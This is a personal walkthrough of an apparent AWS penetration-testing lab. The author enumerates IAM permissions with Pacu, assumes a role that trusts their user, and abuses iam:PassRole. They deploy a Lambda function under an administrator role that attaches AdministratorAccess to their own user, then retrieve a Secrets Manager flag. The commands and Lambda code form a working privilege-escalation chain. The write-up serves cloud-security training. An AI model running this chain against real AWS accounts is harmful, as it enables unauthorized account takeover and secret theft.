# Objective
Hack Smarter has been hired to perform an AWS Penetration Test. The client has provided you with low-level CLI credentials to their AWS environment. Their primary concern is if an attacker with these credentials can elevate their permissions and fully take over the AWS account.

They have planted a flag in Secrets Manager - if you retrieve this, it demonstrates full compromise.

# Enumerate cloud permissions

![](Pasted%20image%2020261215171124.png)

Ill start by making a new profile with the new credentials i have

```python
Pacu (assume:No Keys Set) > import_keys assume
  Imported keys as "imported-assume"
Pacu (assume:imported-assume) > run iam__enum_permissions
  Running module iam__enum_permissions...
[iam__enum_permissions] Confirming permissions for users:
[iam__enum_permissions]   chris-lab...
[iam__enum_permissions]     Confirmed Permissions for chris-lab
[iam__enum_permissions] iam__enum_permissions completed.

[iam__enum_permissions] MODULE SUMMARY:

  66 Confirmed permissions for user: chris-lab.
   0 Confirmed permissions for 0 role(s).
   0 Unconfirmed permissions for 0 user(s).
   0 Unconfirmed permissions for 0 role(s).
Type 'whoami' to see detailed list of permissions.

Pacu (assume:imported-assume) >
```

Ill run this module in pacu to attempt to enumerate permissions

As seen here this user has quite a lot of permissions

![473](Pasted%20image%2020261215172207.png)

I have a lot of different IAM permissions

The most interesting permission here is `GetAccountAuthorizationDetails`

This allows me to query the full IAM permission graph

I can use the AWS CLI to query this

There is also a policy here that will be worth looking into

![](Pasted%20image%2020261215175933.png)

Ill use the ARN enumerate this policy further

![](Pasted%20image%2020261215180140.png)

An `Allow` on `sts:AssumeRole` with `Resource: "*"` means the IAM policy puts no restriction on which role i can try to assume. The only thing standing between me and assuming any role in this account is that role's own **trust policy** (its `AssumeRolePolicyDocument`) — whether _it_ is willing to accept `chris-lab` as a principal.

From here the next logical path is to look at the roles

```python
❯❯❯ aws iam get-account-authorization-details --profile assume | tee output.json
```

Ill use this command to pull the full IAM permission graph

Ill now open this file in mousepad, and use ctrl+f to find the important data

Searching the file for `"Principal"` shows 8 matches, therefore 8 roles

4 of them start with AWS so likely wont be anything interesting

```json
        {
            "Path": "/",
            "RoleName": "cg-debug-role-lab",
            "RoleId": "AROARPSH4UDW4BMVWYSXB",
            "Arn": "arn:aws:iam::102156247277:role/cg-debug-role-lab",
            "CreateDate": "2026-12-15T17:07:49+00:00",
            "AssumeRolePolicyDocument": {
                "Version": "2012-10-17",
                "Statement": [
                    {
                        "Effect": "Allow",
                        "Principal": {
                            "Service": "lambda.amazonaws.com"
                        },
                        "Action": "sts:AssumeRole"
                    }
                ]
            },
            "InstanceProfileList": [],
            "RolePolicyList": [],
            "AttachedManagedPolicies": [
                {
                    "PolicyName": "AdministratorAccess",
                    "PolicyArn": "arn:aws:iam::aws:policy/AdministratorAccess"
                }
            ],
            "Tags": [
                {
                    "Key": "Name",
                    "Value": "cg-debug-role-lab"
                }
            ],
            "RoleLastUsed": {}
        },
-----------------------------------------------------------         
        {
            "Path": "/",
            "RoleName": "cg-lambdaManager-role-lab",
            "RoleId": "AROARPSH4UDWY3OOU5UEA",
            "Arn": "arn:aws:iam::102156247277:role/cg-lambdaManager-role-lab",
            "CreateDate": "2026-12-15T17:08:05+00:00",
            "AssumeRolePolicyDocument": {
                "Version": "2012-10-17",
                "Statement": [
                    {
                        "Effect": "Allow",
                        "Principal": {
                            "AWS": "arn:aws:iam::102156247277:user/chris-lab"
                        },
                        "Action": "sts:AssumeRole"
                    }
                ]
            },
            "InstanceProfileList": [],
            "RolePolicyList": [],
            "AttachedManagedPolicies": [
                {
                    "PolicyName": "cg-lambdaManager-policy-lab",
                    "PolicyArn": "arn:aws:iam::102156247277:policy/cg-lambdaManager-policy-lab"
                }
            ],
            "Tags": [
                {
                    "Key": "Name",
                    "Value": "cg-debug-role-lab"
                }
            ],
            "RoleLastUsed": {}
        },
 -----------------------------------------------------------       
        {
            "Path": "/",
            "RoleName": "CourseStackAwsLabRole",
            "RoleId": "AROARPSH4UDWXWHNCPA3L",
            "Arn": "arn:aws:iam::102156247277:role/CourseStackAwsLabRole",
            "CreateDate": "2026-07-16T21:11:01+00:00",
            "AssumeRolePolicyDocument": {
                "Version": "2012-10-17",
                "Statement": [
                    {
                        "Effect": "Allow",
                        "Principal": {
                            "AWS": "arn:aws:iam::662863940582:role/CourseStackAwsLabControlPlane"
                        },
                        "Action": "sts:AssumeRole"
                    }
                ]
            },
            "InstanceProfileList": [],
            "RolePolicyList": [
                {
                    "PolicyName": "AllowPassStudentSessions",
                    "PolicyDocument": {
                        "Version": "2012-10-17",
                        "Statement": [
                            {
                                "Effect": "Allow",
                                "Action": [
                                    "sts:AssumeRole"
                                ],
                                "Resource": "arn:aws:iam::102156247277:role/*"
                            }
                        ]
                    }
                }
            ],
            "AttachedManagedPolicies": [
                {
                    "PolicyName": "AdministratorAccess",
                    "PolicyArn": "arn:aws:iam::aws:policy/AdministratorAccess"
                }
            ],
            "Tags": [],
            "RoleLastUsed": {
                "LastUsedDate": "2026-12-15T17:08:05+00:00",
                "Region": "us-east-1"
            }
        },
-----------------------------------------------------------         
        {
            "Path": "/",
            "RoleName": "OrganizationAccountAccessRole",
            "RoleId": "AROARPSH4UDWS33R3PSCG",
            "Arn": "arn:aws:iam::102156247277:role/OrganizationAccountAccessRole",
            "CreateDate": "2026-07-16T21:10:51+00:00",
            "AssumeRolePolicyDocument": {
                "Version": "2012-10-17",
                "Statement": [
                    {
                        "Effect": "Allow",
                        "Principal": {
                            "AWS": "arn:aws:iam::992382618926:root"
                        },
                        "Action": "sts:AssumeRole"
                    }
                ]
            },
            "InstanceProfileList": [],
            "RolePolicyList": [],
            "AttachedManagedPolicies": [
                {
                    "PolicyName": "AdministratorAccess",
                    "PolicyArn": "arn:aws:iam::aws:policy/AdministratorAccess"
                }
            ],
            "Tags": [],
            "RoleLastUsed": {
                "LastUsedDate": "2026-07-16T21:11:01+00:00",
                "Region": "us-east-1"
            }
        }
```

These are the other 4 policies

The `cg-lambdaManager-role-lab` role looks the most interesting since `chris-lab` ARN in set inside the principal

# Assuming the new role

![](Pasted%20image%2020261215191332.png)

Ill assume the role using the current creds and the ARN of the role

![](Pasted%20image%2020261215191547.png)

Then ill configure the new profile for this account

```python
❯❯❯ aws sts get-caller-identity --profile lambdaManager                                                                                         
{
    "UserId": "AROARPSH4UDWY3OOU5UEA:lambdaManager",
    "Account": "102156247277",
    "Arn": "arn:aws:sts::102156247277:assumed-role/cg-lambdaManager-role-lab/lambdaManager"
}
```

I have now assumed this role

![](Pasted%20image%2020261215193500.png)

But now looking at the attached policy for this new role i assumed i see it has `iam:PassRole`, this essentially means i can assign code execution to `cg-debug-role-lab` since that role also trusts lambda and get the code to run as the administrator

# Full admin access

```python
❯❯❯ cat > lambda_function.py << 'EOF'
import boto3

def lambda_handler(event, context):
    username = "chris-lab"
    admin_policy_arn = "arn:aws:iam::aws:policy/AdministratorAccess"
    iam = boto3.client('iam')
    try:
        iam.attach_user_policy(UserName=username, PolicyArn=admin_policy_arn)
        print(f"Successfully attached AdministratorAccess to user {username}")
    except Exception as e:
        print(f"Error attaching policy: {str(e)}")
EOF

❯❯❯ zip function.zip lambda_function.py
  adding: lambda_function.py (deflated 42%)
```

First ill create the python script with the help of AI

Then ill zip the file

```python
❯❯❯ aws lambda create-function \
  --function-name priv-esc \
  --runtime python3.12 \
  --role 'arn:aws:iam::102156247277:role/cg-debug-role-lab' \
  --handler lambda_function.lambda_handler \
  --zip-file fileb://function.zip \
  --profile lambdaManager --region us-east-1
{
    "FunctionName": "priv-esc",
    "FunctionArn": "arn:aws:lambda:us-east-1:102156247277:function:priv-esc",
    "Runtime": "python3.12",
    "Role": "arn:aws:iam::102156247277:role/cg-debug-role-lab",
    "Handler": "lambda_function.lambda_handler",
    "CodeSize": 429,
    "Description": "",
    "Timeout": 3,
    "MemorySize": 128,
    "LastModified": "2026-12-15T20:20:48.554+0000",
    "CodeSha256": "9TiGZkGb2Miy/VHNkSPWz4MjYH9Mr4bATl5cCne9r2g=",
    "Version": "$LATEST",
    "TracingConfig": {
        "Mode": "PassThrough"
    },
    "RevisionId": "698ac024-604d-4e2a-a028-c1269917eeb2",
    "State": "Pending",
    "StateReason": "The function is being created.",
    "StateReasonCode": "Creating",
    "PackageType": "Zip",
    "Architectures": [
        "x86_64"
    ],
    "EphemeralStorage": {
        "Size": 512
```

Then ill create a new function, giving it the role that will execute the code, and also the zip file

```python
❯❯❯ aws lambda invoke --function-name priv-esc output.json --profile lambdaManager   
{
    "StatusCode": 200,
    "ExecutedVersion": "$LATEST"
}
```

Now ill just invoke the new function i made

```python
❯❯❯ aws iam list-attached-user-policies --user-name chris-lab --profile assume   
{
    "AttachedPolicies": [
        {
            "PolicyName": "cg-chris-policy-lab",
            "PolicyArn": "arn:aws:iam::102156247277:policy/cg-chris-policy-lab"
        },
        {
            "PolicyName": "AdministratorAccess",
            "PolicyArn": "arn:aws:iam::aws:policy/AdministratorAccess"
        }
    ]
}
```

Now if i check the attached policies for my original user i can see `AdministratorAccess`

![](Pasted%20image%2020261215202458.png)

Now i can use this access to reach the secretsmanager where the flag is stored

![](Pasted%20image%2020261215202552.png)

Lab complete!







